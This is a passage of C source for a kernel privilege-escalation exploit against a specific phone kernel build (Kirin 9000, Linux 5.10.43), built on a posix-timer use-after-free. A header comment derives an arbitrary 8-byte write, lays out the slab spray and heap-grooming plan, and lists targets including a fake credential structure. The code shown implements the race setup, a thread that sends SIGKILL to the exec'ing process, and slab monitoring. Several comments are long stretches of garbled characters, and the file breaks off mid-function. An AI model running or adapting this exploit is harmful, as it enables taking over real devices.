/*
 * NOP-AN00 (Kirin 9000, 5.10.43) 闂?CVE-2026-98260 UAF -> 8-byte NULL write.
 *
 * Why this file exists
 * --------------------
 * The 43499 route (futex-PI stale waiter -> rt_mutex_adjust_prio_chain ->
 * rb_erase) is fatal on this build: every configuration that actually runs the
 * chain panics, and the erase happens inside rt_mutex_adjust_prio_chain(), which
 * this vendor kernel patched (CONFIG_HW_FUTEX_PI).
 *
 * 98260 gives the *same* primitive shape (an rb_erase() on attacker-influenced
 * memory) but the erase runs from release_task() -> __exit_signal() ->
 * posix_cpu_timers_exit() -> cleanup_timerqueue() -> timerqueue_del(), i.e. in
 * the *reaper's* context, with timing we fully control.  Nothing on that path
 * touches rt_mutex code.
 *
 * Primitive derivation (verified against the vendor 5.10.43 source + the
 * on-device disassembly of timerqueue_del @0xffffffc010b065f8):
 *
 *   while ((node = head->rb_leftmost)) {        cleanup_timerqueue()
 *       timerqueue_del(head, node):
 *           if (node->pc == node) WARN_ON_ONCE
 *           if (head->rb_leftmost == node)  head->rb_leftmost = rb_next(node)
 *           rb_erase(node, head)
 *           node->pc = node                     RB_CLEAR_NODE
 *       ((struct cpu_timer *)node)->head = NULL;   // node + 0x20
 *   }
 *
 *   rb_erase() with node->rb_left = T (non-NULL) and node->rb_right = NULL
 *   takes the "still case 1, child is rb_left" arm:
 *       T->__rb_parent_color = node->pc;   <-- *** (u64 *)T = node->pc ***
 *       __rb_change_child(node, T, pc & ~3, head)
 *
 *   With node->pc == 0 the write is a plain 8-byte NULL and rb_next() returns
 *   NULL (parent NULL), so the cleanup loop terminates after one iteration and
 *   the only side effect is head->rb_node = T inside the dying task_struct.
 *
 * So the fake node needs exactly three qwords:
 *       node + 0x00 = 0      (pc, red, parent NULL)
 *       node + 0x08 = 0      (rb_right)
 *       node + 0x10 = T      (rb_left = the write target)
 *
 * Geometry, measured on this device (/proc/slabinfo is world readable here):
 *   posix_timers_cache  objsize 280 (0x118)  objperslab 29  pagesperslab 2
 *   -> order-1 slab (8 KiB), stride 0x118, objects at slab_base + k*0x118
 *   struct k_itimer: it.cpu.node @0x78, cpu_timer.head @0x98, firing @0xb8
 *      (posix_cpu_timer_create: add x10,x0,#0x78 ; str x10,[x0,#0x78]
 *                               str x8,[x0,#0xa0]  ; ldr w8,[x19,#0xb8])
 *
 * SLAB_FREELIST_RANDOM is on, so we must not assume *which* of the 29 slots the
 * victim occupies.  The payload therefore places T at *every* slot's rb_left
 * position (29 qwords), and because a stale node can only ever sit on one of
 * those grid positions, a single 4 KiB page is correct for either half of the
 * slab.  The three grid fields never collide with each other (checked: 280d is
 * never 8 or 16 mod 4096 for d in 0..28), so the pattern is unambiguous.
 *
 * Conversely a *wrong* guess is harmless: a node that lands on zeros sees
 * pc == 0, rb_right == 0, rb_left == 0 -> parent NULL -> "head->rb_node = 0"
 * and rb_next() returns NULL, i.e. no crash and no write.  Miss == no-op.
 *
 * Reclaim: the victim k_itimer is freed through call_rcu(), so we wait out a
 * grace period, then drain posix_timers_cache (free our prefill, churn
 * alloc/free) so the now-empty order-1 slab is handed back to the buddy
 * allocator, then spray anon pages carrying the payload, and only then reap the
 * held zombie.  reap -> release_task(victim) -> the write fires.
 *
 * The victim must be a *zombie we hold*: the exec'ing non-leader becomes the
 * group leader after de_thread() (exchange_tids), so on the failed exec it hits
 * "autoreap = thread_group_empty() && do_notify_parent()" -> the parent decides,
 * and as long as we do not reap it the stale node is untouched.
 *
 * usage:
 *   ./t98260 --slide 0x22afc80000 --target bootid          # oracle round
 *   ./t98260 --slide 0x... --target panic --rounds 8
 *   ./t98260 --slide 0x... --target addr:0xffffffc0...     # explicit
 *   ./t98260 --slide 0x... --target node:cred              # fake-cred round
 *
 * NOTE: every "target" round performs ONE 8-byte write and is destructive to
 * the posix_timers_cache state; run one target per invocation.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/wait.h>
#include <net/if.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "targets.h"

#define PAGE 4096UL
#define SLAB_PAGES 2UL                 /* order-1 */
#define TIMER_OBJS_PER_SLAB 29
#define TIMER_STRIDE 0x118UL
#define TIMER_NODE_OFF 0x80UL          /* 闂傚倸鍊搁崐鎼佸磹閹间礁纾归柟闂寸绾惧湱鈧懓瀚崳纾嬨亹閹烘垹鍊炲銈嗗笒椤︿即寮查鍫熷仭婵犲﹤鍟撮崣鍕煏閸℃鏆ｅ┑锛勬焿椤︽挳鏌ｉ鐔烘噰闁哄本鐩濠氼敇濠婂啠鍋撻幇鏉跨；闁规崘顕ч柨銈嗕繆閵堝嫯顔夐柟宄版惈椤啴濡堕崱妤€娼戦梺绋款儐閹稿墽妲愰幒鎾崇窞濠电姴楠稿▓鑸电節閵忥綆娼愭繛鍙夘焽閹广垹鈹戦崱鈺傚兊濡炪倖鎸炬慨鎾嵁濡ゅ懏鈷掑ù锝呮憸缁夋椽鏌涚€ｎ亷韬€规洘婢樿灃闁告侗鍘芥潏鍫ユ⒑閸愬弶鎯堥柟鍐茬箻閹繝鎮㈤幖鐐扮盎闂佽宕樺▔娑欑瑜嶉…鑳檪缂佺姵鎹囧濠氬灳瀹曞洦娈曢梺閫炲苯澧寸€规洑鍗抽獮姗€鎳滃▓鎸庣稐闂備礁婀遍崕銈夈€冮崨杈剧稏闁告稑鐡ㄩ悡鐔镐繆椤栨繃顏犻柨娑樼Т闇夋繝濠傚暟閸╋絾鎱ㄦ繝鍕笡闁瑰嘲鎳樺畷銊︾節閸愩劌澹嶉梻鍌欒兌閹虫捇宕查弻銉晞濠㈣泛锕﹂弳锔界節婵犲倸鏋ゆ繛灏栨櫊閹銈﹂幐搴哗闂佹眹鍊曠€氭澘顫忓ú顏咁棃婵炴垼浜崝鎼佹⒑缁嬪灝鐦ㄩ柛锝忕到椤曪綁濡搁敂缁㈡祫闁诲函缍嗛崑鍡涘储閸楃儐娓婚柕鍫濇婵倿鏌涙繝鍐╃鐎殿喗鎮傚顕€鍩€椤掑嫬桅闁告洦鍨板Λ姗€鏌熺粙鍨槰闁逞屽墯椤掝暈_cpu_timer_set 闂?#0xa0(head)/#0x98(expires) */
#define CPU_TIMER_HEAD_REL 0x20UL

#define HAMMER_STACK (256 * 1024)
#define VMA_COUNT 40000
#define LOCKERS 2
#define SPRAY_PAGES 6144
#define PREFILL_MAX 60000
#define CHURN 1024

/* the exec window we must land in is a few microseconds wide, so the lockers
 * have to hold mmap_write_lock almost permanently: mprotect() over a
 * VMA-fragmented range is O(#VMAs) *inside* the write lock.  40k VMAs give a
 * millisecond-scale hold, which is what turns the race from ~1% into ~100%. */
static int g_vma_count = VMA_COUNT;

static unsigned long long g_slide;
static int g_verbose = 1;
static int g_guarded;   /* this round's prefill must survive free_prefill() */

/* reclaim medium: 0 = IPv6 multicast source filter (kmalloc-256, order-1 --
 * same order as the victim slab, the only one that can be taken directly),
 * 1 = AF_UNIX skb (kmalloc-8k, order-3), 2 = /dev/ptmx tty buffer (kmalloc-2k,
 * order-3).  The two order-3 media need the freed 8 KiB block to coalesce to
 * exactly order 3 *and* free_area[3] to be empty, which is why they miss. */
#define MED_MSF 0
#define MED_SKB 1
#define MED_PTMX 2
static int g_medium = MED_MSF;

/* ---------------- logging ---------------- */
static void logf_(const char *fmt, ...)
{
    struct timespec ts;
    va_list ap;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    fprintf(stderr, "[%3ld.%03ld] ", (long)ts.tv_sec, ts.tv_nsec / 1000000);
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fflush(stderr);
}

/* ---------------- shared trigger state ---------------- */
static volatile int *g_stop;
static int g_hammer_stop_fd = -1;

struct child_ctx {
    int c2p;   /* child -> parent */
    int p2c;   /* parent -> child */
};

static volatile int *g_ham;          /* shared page: survives fork */
#define g_ham_stop (*g_ham)

/* Lockers: spin mprotect() over a VMA-fragmented range.  mprotect takes
 * mmap_write_lock, which is what exec_mmap()'s mmap_read_lock_killable() must
 * contend with so that SIGKILL makes it return -EINTR. */
static void *g_frag;
static size_t g_frag_len;

static void pin_cpu(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu % 8, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static void unpin_cpu(void)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    for (int i = 0; i < 8; i++)
        CPU_SET(i, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static int g_locker_idx;

static int locker_fn(void *arg)
{
    int prot = PROT_NONE;
    int idx = __sync_fetch_and_add(&g_locker_idx, 1);
    (void)arg;
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    pin_cpu(idx ? 3 : 1);
    {
        struct timespec t0, t1;
        long rc;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        rc = syscall(SYS_mprotect, g_frag, g_frag_len, PROT_NONE);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        logf_("  [locker%d] mprotect(%zu)=%ld errno=%d in %ldus\n", idx,
              g_frag_len, rc, rc < 0 ? errno : 0,
              (long)((t1.tv_sec - t0.tv_sec) * 1000000 +
                     (t1.tv_nsec - t0.tv_nsec) / 1000));
        prot = PROT_READ;
    }
    while (!g_ham_stop) {
        syscall(SYS_mprotect, g_frag, g_frag_len, prot);
        prot = (prot == PROT_NONE) ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}

static int hammer_fn(void *arg)
{
    (void)arg;
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    pin_cpu(4);
    while (!g_ham_stop) {
        void *p = mmap(NULL, 64 * 1024, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p != MAP_FAILED) {
            mprotect(p, 64 * 1024, PROT_READ);
            munmap(p, 64 * 1024);
        }
    }
    _exit(0);
}

static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HAMMER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HAMMER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HAMMER_STACK);
    return p;
}

static int open_fragmented_range(unsigned long npages)
{
    size_t len = npages * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    unsigned long i;

    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED) {
        close(fd);
        return -1;
    }
    for (i = 0; i < npages; i++) {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            break;
    }
    close(fd);
    /* the untouched tail stays as one big PROT_NONE VMA: drop it */
    if (i < npages)
        munmap((char *)base + i * PAGE, (npages - i) * PAGE);
    g_frag = base;
    g_frag_len = i * PAGE;
    return (int)i;
}

/* ---------------- the exec'ing thread ---------------- */
static int g_etid_seen;
static pid_t g_etid;
static int g_fd_to_parent = -1;
static int g_fd_from_parent = -1;

static void write_all(int fd, const void *b, size_t n)
{
    const char *p = b;
    while (n) {
        ssize_t w = write(fd, p, n);
        if (w <= 0) {
            if (errno == EINTR)
                continue;
            _exit(2);
        }
        p += w;
        n -= (size_t)w;
    }
}

static int read_all(int fd, void *b, size_t n)
{
    char *p = b;
    while (n) {
        ssize_t r = read(fd, p, n);
        if (r <= 0) {
            if (r < 0 && errno == EINTR)
                continue;
            return -1;
        }
        p += r;
        n -= (size_t)r;
    }
    return 0;
}

/* blocking read of exactly one byte, bounded by `ms`.  The exec thread can end
 * up stuck inside the kernel (see handle_posix_cpu_timers()), so every wait on
 * the child must have a deadline. */
static int read_byte_timeout(int fd, char *out, int ms)
{
    while (ms > 0) {
        fd_set rf;
        struct timeval tv;
        int step = ms > 100 ? 100 : ms;
        int r;

        FD_ZERO(&rf);
        FD_SET(fd, &rf);
        tv.tv_sec = 0;
        tv.tv_usec = step * 1000;
        r = select(fd + 1, &rf, NULL, NULL, &tv);
        if (r > 0)
            return read(fd, out, 1) == 1 ? 0 : -1;
        if (r < 0 && errno != EINTR)
            return -1;
        ms -= step;
    }
    return -1;
}

static void *exec_thread_fn(void *arg)
{
    timer_t t;
    struct sigevent ev;
    struct itimerspec its;
    char c;
    (void)arg;

    pin_cpu(5);
    /* Report our tid first: the parent needs it to poll tgkill() for the
     * de_thread() exchange.  Then wait for 'P' -- the parent allocates the
     * prefill batch *now*, so the victim k_itimer below is served from a slab
     * that is entirely ours (and therefore can become empty later). */
    g_etid = (pid_t)syscall(SYS_gettid);
    write_all(g_fd_to_parent, &g_etid, sizeof(g_etid));

    if (read_all(g_fd_from_parent, &c, 1) != 0 || c != 'P')
        _exit(0);

    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &t) != 0)
        logf_("  [!] timer_create failed: %d\n", errno);
    memset(&its, 0, sizeof(its));
    /* 200 ms of *own* CPU time: armed, never expires during the attack. */
    its.it_value.tv_nsec = 200 * 1000 * 1000;
    if (timer_settime(t, 0, &its, NULL) != 0)
        logf_("  [!] timer_settime failed: %d\n", errno);

    c = 'T';
    write_all(g_fd_to_parent, &c, 1);

    if (read_all(g_fd_from_parent, &c, 1) != 0)
        _exit(0);

    {
        char *const argv[] = { (char *)"t98260", (char *)"--execed", NULL };
        int e;

        execve("/proc/self/exe", argv, NULL);
        e = errno;
        /* Only -EINTR out of exec_mmap()'s killable mmap lock proves we got past
         * de_thread(): exchange_tids() + release_task(old_leader) left the struct
         * pid stored in our k_itimer detached, so at do_exit() ->
         * exit_itimers() -> posix_cpu_timer_del() the
         * cpu_timer_task_rcu() == NULL early exit skips cpu_timer_dequeue() and
         * release_posix_timer() frees the k_itimer with
         * tsk->posix_cputimers.bases[CPUCLOCK_SCHED].tqhead still pointing at our
         * node.  The pending SIGKILL is fatal and unblockable, so this thread
         * never runs user code again -- the write must therefore happen on the
         * reap path in release_task(), which is what the parent steers. */
        logf_("  [!] execve returned: %d (%s)\n", e, strerror(e));
        write_all(g_fd_to_parent, e == EINTR ? "S" : "X", 1);
    }
    _exit(0);
}

static void child_main(void)
{
    void *stack = malloc(HAMMER_STACK);
    pthread_t th;
    char c;
    int n;

    if (!stack)
        _exit(2);

    /* fragmented VMA range for the lockers (shared with them via CLONE_VM) */
    n = open_fragmented_range((unsigned long)g_vma_count);
    if (n < 256)
        n = -1;
    /* first message on the pipe: achieved VMA count (-1 = setup failed) */
    write_all(g_fd_to_parent, &n, sizeof(n));
    if (n < 0)
        _exit(2);

    g_ham_stop = 0;
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
            _exit(2);
    if (spawn_vm_helper(hammer_fn) < 0)
        _exit(2);

    if (pthread_create(&th, NULL, exec_thread_fn, NULL) != 0)
        _exit(2);

    for (;;)
        pause();
}

/* ---------------- killer (parent side) ---------------- */
static pid_t g_target_tgid;
static pthread_t g_killer_th;
static int g_killer_run;
static volatile int g_killed;
static int g_kill_delay_us;
static volatile int g_killer_deadline;

static void *killer_fn(void *arg)
{
    unsigned spin = 0;
    (void)arg;
    pin_cpu(2);
    /* Wait until the per-thread CPU timer's owning PID has been exchanged away
     * by de_thread(): after exchange_tids() + release_task(leader) the old tid
     * stops resolving, and the exec is at/after exec_mmap()->mmap_read_lock_killable().
     * Only then does the SIGKILL turn into -EINTR instead of killing a
     * pre-de_thread thread. */
    for (;;) {
        if (!g_killer_run)
            return NULL;
        if (syscall(SYS_tgkill, g_target_tgid, g_etid, 0) < 0 && errno == ESRCH)
            break;
        if (++spin > 20000000u) {
            g_killer_deadline = 1;
            break;
        }
#ifdef __aarch64__
        __asm__ __volatile__("yield" ::: "memory");
#else
        sched_yield();
#endif
    }
    if (g_kill_delay_us > 0)
        usleep((useconds_t)g_kill_delay_us);
    syscall(SYS_tgkill, g_target_tgid, g_target_tgid, SIGKILL);
    g_killed = 1;
    return NULL;
}

/* ---------------- posix_timers_cache shaping ---------------- */
/* /proc/slabinfo is world-readable on this device, which gives us a direct
 * observation of whether the drain really returned the order-1 slab to the
 * buddy allocator (num_objs drops) and whether the spray re-grew the cache
 * (which would mean a fresh slab stole our page). */
static long slab_slabs(const char *name)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char l[512];
    long sd = -1;
    size_t nl = strlen(name);

    if (!f)
        return -1;
    while (fgets(l, sizeof l, f)) {
        if (strncmp(l, name, nl) || l[nl] != ' ')
            continue;
        {
            char *p = strstr(l, "slabdata");
            if (p)
                sd = atol(p + 8);
        }
        break;
    }
    fclose(f);
    return sd;
}

/* k_itimer 闂傚倸鍊搁崐鎼佸磹閹间礁纾归柟闂寸绾惧綊鏌ｉ幋锝呅撻柛濠傛健閺屻劑寮撮悙娴嬪亾瑜版帒纾块柟瀵稿У閸犳劙鏌ｅΔ鈧悧鍡欑箔閹烘梻纾奸柍褜鍓氬鍕沪缁嬪じ澹曢梺绋跨箰椤︻垱绂嶆ィ鍐┾拺闂侇偆鍋涢懟顖涙櫠閹绢喗鐓曢柍瑙勫劤娴滅偓淇婇悙顏勨偓鏍暜婵犲洦鍤勯柛顐ｆ礃閸嬪倹銇勯弽顐沪闁绘挻娲樻穱濠囧Χ閸屾矮澹曢梻浣告憸閸犲骸顭囬敓鐘茬畺濡わ絽鍟崐濠氭煢濡警妲烘い鏂挎嚇濮婃椽鎳為妷鍐句邯钘濋梺顒€绋侀弫濠囨煙閻戞ê鐒炬繛鎾愁煼閺屾洟宕煎┑鍥舵！濡炪們鍎卞Λ婵嬪蓟濞戞埃鍋撻敐搴′簻濠殿喖绉堕埀顒冾潐濞诧箓宕戦崟顔句簷闂備礁鎲℃笟妤呭窗閹烘绠柧蹇撴贡绾捐偐绱撴担闈涚仼妤犵偞鐗犻弻鐔风暋闁箑鍓板銈庡幖濞差參鐛崶顒佸亱闁割偁鍨归獮鍫ユ⒒娴ｅ憡鎯堥柛鐔哄█瀹曟垿骞樼紒妯煎弳濠殿喗顭堥崺鏍偂?call_rcu闂傚倸鍊搁崐鎼佸磹閹间礁纾归柟闂寸绾惧綊鏌ｉ幋锝呅撻柛濠傛健閺屻劑寮崼鐔告闂佺顑嗛幐鍓у垝椤撶偐妲堟俊顖濐嚙濞呇囨⒑濞茶骞楅柣鐔叉櫊瀵鎮㈤崨濠勭Ф闂佽鍨庨崨顔ф帡姊绘担鑺ャ€冪紒鈧担鑲濇稑鈹戠€ｎ亣鎽曢梺鎸庣箓閹冲危閸喐鍙忔俊顖氥仒閸氼偊鏌熼崗鍛伕 濠电姷鏁告慨鐑藉极閸涘﹥鍙忛柣鎴ｆ閺嬩線鏌熼梻瀵割槮缁炬儳顭烽弻锝夊箛椤掍焦鍎撻梺鎼炲妼閸婂潡寮诲☉銏╂晝闁挎繂妫涢ˇ銉х磽娴ｅ搫小闁告濞婂璇测槈閵忊晜鏅濋梺鎸庣箓濡盯藝閵夆晜鈷戦柟鑲╁仜婵″ジ鏌涙繝鍌涘仴鐎殿喛顕ч埥澶愬閳╁啯鐝曢梺鑽ゅТ濞诧箒銇愰崘顏嗕笉闁告繂瀚峰〒濠氭煏閸繈顎楀ù婊勭箖缁绘盯鎳犻鈧弸娑氣偓娈垮枛椤兘寮幘缁樺亹闁肩⒈鍓﹀Σ浼存⒒娓氣偓濞佳団€﹂崼銉ョ？妞ゆ洍鍋撶€规洘鍨块獮妯尖偓闈涙憸閻﹀牆鈹戦鏂や緵闁告ê銈稿畷?slab 濠电姷鏁告慨鐑藉极閸涘﹥鍙忛柣鎴ｆ閺嬩線鏌熼梻瀵割槮缁炬儳顭烽弻锝夊箛椤掍焦鍎撻梺鎼炲妼閸婂潡骞冪憴鍕闁瑰嘲鐭堥崝鍛攽閻愭彃鎮戦柣妤佹礋閸╃偤骞嬮敂钘変汗闁诲骸婀辨慨鎾夊┑鍫㈢＝濞达絿鎳撴慨鍫熴亜閵娿儻韬€殿喖顭烽幃銏ゅ礂閼测晛濮洪梻浣瑰濞插秹宕戦幘缁樼厱闁哄啯鎸鹃悾鐢告煛鐏炶濡奸柍瑙勫灴瀹曞崬螣閾忓湱宕洪梻鍌欑劍濡炲潡宕㈡禒瀣仭闁挎梻鍋撳畷鍙夌箾閹存瑥鐏╂鐐灪娣囧﹪顢涘顓熷創婵犳鍠撻崹褰掑煘閹达附鍊烽柤纰卞墮椤ｅ爼姊洪崨濠冣拹闁搞劎鏁婚敐鐐剁疀濞戞瑦鍎梺闈╁瘜閸橀箖鎮￠幘缁樷拺闁革富鍙庨悞楣冩倵濞戞帗娅婃鐐茬箲濞煎繘濡歌椤旀洟姊虹憴鍕姢妞ゆ洦鍙冮妴鍌炲矗婢跺牅绨婚梺闈涱焾閸庤顔忛妷鈺傜厽闁挎繂鎳庡Σ濠氭煃鐟欏嫬鐏╅柍褜鍓ㄧ紞鍡樼閻愭牳鍥级濞嗙偓瀵岄梺闈涚墕濡稒鏅堕鍌滅＜閻庯綆鍋呭畷宀€鈧娲忛崹铏圭矉閹烘柡鍋撻敐搴′簮闁归攱妞藉濠氬磼濮樺崬顤€婵炴挻纰嶉〃濠囧箖閻愭番鍋呴柛鎰ㄦ櫇閸橀亶鏌熼崗鑲╂殬闁告柨顑夐獮澶愭倷椤戝彞绨婚梺闈涚箚閸撴繈藟閸儲鐓欐い鏃囧吹閻瑩鏌熼鑽ょ煓闁诡喚鏅崰濠冨緞鐏炵晫鍝庨梻鍌氬€风粈渚€骞栭位鍥敍閻愭潙浜遍梺鍛婃处閸ㄦ壆绮堟径灞稿亾閸忓浜鹃梺鍛婃礀閿曘倝藝闁秴鐒垫い鎺戯功缁夌敻鏌涢悩鎰佹疁闁诡噯绻濆畷姗€顢旈崨顓熺€炬繝鐢靛Т閿曘倝鎮ч崱娆戠焼闁割偆鍠撶粻楣冩煕閳╁喚娈滈柣娑欑矒閺屻倝寮堕幐搴′淮濠殿喖锕ュ浠嬨€佸Δ鍛劦妞ゆ帒鍊婚惌鎾绘倵閻㈡鐒炬い銉﹁壘閳规垿鎮╁畷鍥舵殹闂佺粯鎸鹃崰鏍蓟閻斿吋鐒介柨鏇楀亾闁哄鍠栭弻锟犲幢韫囨梹鐝氶梺?free_prefill()
 * 濠电姷鏁告慨鐑藉极閸涘﹥鍙忛柣鎴ｆ閺嬩線鏌熼梻瀵割槮缁炬儳顭烽弻锝夊箛椤掍焦鍎撻梺鎼炲妼閸婂潡寮诲☉銏╂晝闁挎繂妫涢ˇ銉╂⒑閽樺鏆熼柛鐘崇墵瀵寮撮悢铏诡啎闂佺粯鍔﹂崜姘舵偟閿曞倹鈷戦弶鐐村椤︼箓鎮楀顐㈠祮鐎殿喛顕ч埥澶娢熼柨瀣垫綌婵犵數鍋涘Λ娆撳礉濡ゅ啰鐭欓柛銉㈡櫇绾?after-drain 濠电姷鏁告慨鐑藉极閸涘﹥鍙忛柣鎴ｆ閺嬩線鏌熼梻瀵割槮缁惧墽绮换娑㈠箣濞嗗繒鍔撮梺杞扮椤戝棝濡甸崟顖氱閻犺櫣鍎ら悗楣冩⒑閸涘﹦鎳冪紒缁橈耿楠炲啫螖閸涱噮妫冨┑鐐村灦閻燂箓宕伴幇鐗堚拺婵炶尪顕ч獮妤呮煙閻熺増鎼愭い顐㈢箲缁绘繂顫濋鍕暪闂備胶绮弻銊╁床閺屻儳宓侀煫鍥ㄧ⊕閳锋垹绱撴担鑲℃垿鍩涢幒鎾变簻妞ゆ挾鍋熸晶銏＄箾閸℃劕鐏查柟顔界懅閸犲﹤螣鏉炴澘顥氶梻浣侯焾缁绘劙藝椤栨稓顩插Δ锝呭暞閳锋垿姊洪銈呬粶闁兼椿鍨遍弲鍫曞箻椤旂晫鍘?536 濠?slab闂傚倸鍊搁崐鎼佸磹閹间礁纾归柟闂寸绾惧綊鏌ｉ幋锝呅撻柛濠傛健閺屻劑寮崼鐔告闂佺顑嗛幐鍓у垝椤撶偐妲堟俊顖濐嚙濞呇囨⒑濞茶骞楅柣鐔叉櫊瀵鎮㈤崨濠勭Ф婵°倧绲介崯顖烆敁瀹ュ鈷戠紒瀣仢椤掋垺淇婇銏犳殻鐎殿喖顭锋俊鍫曞触閵堝懏璐￠柍褜鍓ㄧ紞鍡涘磻閸涱収鐔嗛柟鐑橆殕閳?0.7s 闂傚倸鍊搁崐鎼佸磹閹间礁纾归柟闂寸绾剧懓顪冪€ｎ亝鎹ｉ柣顓炴閵嗘帒顫濋敐鍛婵°倗濮烽崑娑⑺囬悽绋挎瀬闁瑰墽绮崑鎰版煕閹邦剙绾ч柣銈呭濮婄粯鎷呴崨濠傛殘闂佸湱顭堝Λ婵嬪春閳ь剚銇勯幒鎴濐仼缁炬儳顭烽弻鐔兼倷椤掍胶浼囧┑鈩冨絻閻楁捇寮婚悢鍏煎€绘俊顖濐嚙闂夊秹姊虹紒妯肩畺婵炶尙鍠庨～蹇撁洪鍕炊闂佸憡娲﹂崜娆忊枍閿濆鈷戠紓浣诡焽婢ь亪鏌曢崼鐔稿€愰柣娑卞櫍瀹曟﹢顢欓懖鈺佸箰闂備礁鎲￠崝锔界閻愮儤鏅繝濠傚暊閺€浠嬫煃閽樺顥滈柣蹇ョ畵閺岋繝鍩€椤掍焦缍囬柍瑙勫劤娴滈箖鏌涢…鎴濅簽濠⒀呮暬閺屸€崇暆鐎ｎ剛蓱闂佽鍨卞Λ鍐极瀹ュ绀嬫い鎾跺枑椤斿棝姊婚崒娆掑厡妞ゎ厼鐗撻弻濠囨晲閸℃瑯娲搁梺鍓插亝濞叉粌鐣垫担绯曟斀闁绘ɑ褰冮弳鐐烘煕鎼达絽鏋涢柡灞炬礃缁绘繆绠涢弴鐘虫濠?73闂傚倸鍊搁崐鎼佸磹閹间礁纾归柟闂寸绾剧懓顪冪€ｎ亜顒㈡い鎰Г閹便劌顫滈崱妤€鈷掗梺缁樺笧閺咁偊骞夌粙娆惧悑闁割偒婢€缂冩洖鈹戦悩鑼闁哄绨遍崑鎾诲即閵忕姷鐤囬柟鑹版彧缁蹭粙藟濮樿鲸鍠愰柣妤€鐗嗙粭姘舵煟閹惧鎳囨慨濠傤煼瀹曟帒顫濋悡搴㈩啀婵＄偑鍊х拋锝囩不閹捐钃熼柨鏇炲€哥粈鍐┿亜韫囨挸顏柣搴ｅ亾缁绘盯鏁愰崨顔芥倷闂佹寧娲︽禍婵囩┍婵犲洤閱囬柡鍥╁仧閿涙粌鈹戦鏂や緵闁稿瀚拌棢婵鍩栭埛鎺懨归敐鍫燁仩閻㈩垱鐩弻鐔虹矙鐠恒劌鐓熼悗瑙勬礃閸旀洟鍩為幋鐘亾閿濆簼娴烽柟鑺ユ礋濮婅櫣绱掑Ο鑽ゅ弳闂佸憡鑹鹃澶婄暦閹邦喚纾兼俊顖氭贡缁犳艾顪冮妶鍡欏缂佽鍟撮、鏃堟偐鐟佷礁缍婇幃鈺呭传閸曨亝鐫忕紓鍌欐祰妞存悂骞愭繝姘闁告稒娼欐导鐘绘煕閺囩喎鐓€缂傚秳绶氬璇测槈閵忕姈鈺冩喐鎼淬劌姹叉い鎺戝閻撳啴鏌曟径娑㈡妞ゃ儱鐗忛埀顒冾潐濞叉﹢鏁冮姀銈冣偓浣糕枎閹惧啿绨ユ繝銏ｎ嚃閸ㄦ澘煤閿曞倹鍋傞柡鍥╁枂娴滄粓鏌熼弶鍨暢闁诡喛鍋愮槐鎺楁偐閾忣偄纾抽梺鍝勭灱閸犳牠銆佸☉姗嗙叆闁告剬鍕垫綗濠电姵顔栭崰鏍晝閵夈儺娓诲ù鐘差儏缁犳牗绻濇繝鍌滃闁绘挻绋戦湁闁挎繂娲ㄩ妴濠囨煙閺嬵偄鈧繂顫忕紒妯诲閻熸瑥瀚禒鈺呮⒑閸涘﹥鐓ラ柣顓炲€块獮鍐ㄎ熺悰鈩冩杸闁诲函缍嗛崑鍕婵傚憡鈷戠紓浣姑悘杈ㄤ繆椤愩垹顏柡灞筋儔瀹曞爼顢楁担鍝勫箰闂備焦鎮堕崕顕€寮插☉銏犲嚑閹兼番鍔嶉悡鍐喐濠婂牆绀堟繛鎴欏灩缁€鍌涙叏濡炶浜鹃悗娈垮枛椤攱淇婇懜闈涚窞濠电姴瀚烽崯鍥р攽閻愯埖褰х紓宥佸亾濡炪値鍋勯ˇ鐢稿蓟閵娾晩鏁囬柕蹇婃閹锋椽姊洪崨濠勨槈闁挎洏鍎甸崺娑㈠箛閻楀牏鍘介梺缁樻煥瀵泛鈻嶉崨顔轰簻?*/
static void wait_drain(long max_slabs, int ms_max)
{
    int ms = 0;

    while (ms < ms_max) {
        long s = slab_slabs("posix_timers_cache");
        if (s >= 0 && s <= max_slabs)
            break;
        usleep(5000);
        ms += 5;
    }
    logf_("  drain-wait: %dms posix_slabs=%ld\n", ms,
          slab_slabs("posix_timers_cache"));
}

/* active/objs of one cache: needed to know how many objects the spray has to
 * allocate before SLUB is forced to allocate a brand new slab (which is the
 * allocation that can take the block we just freed). */
static int slab_stats(const char *name, long *active, long *objs)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char l[512];
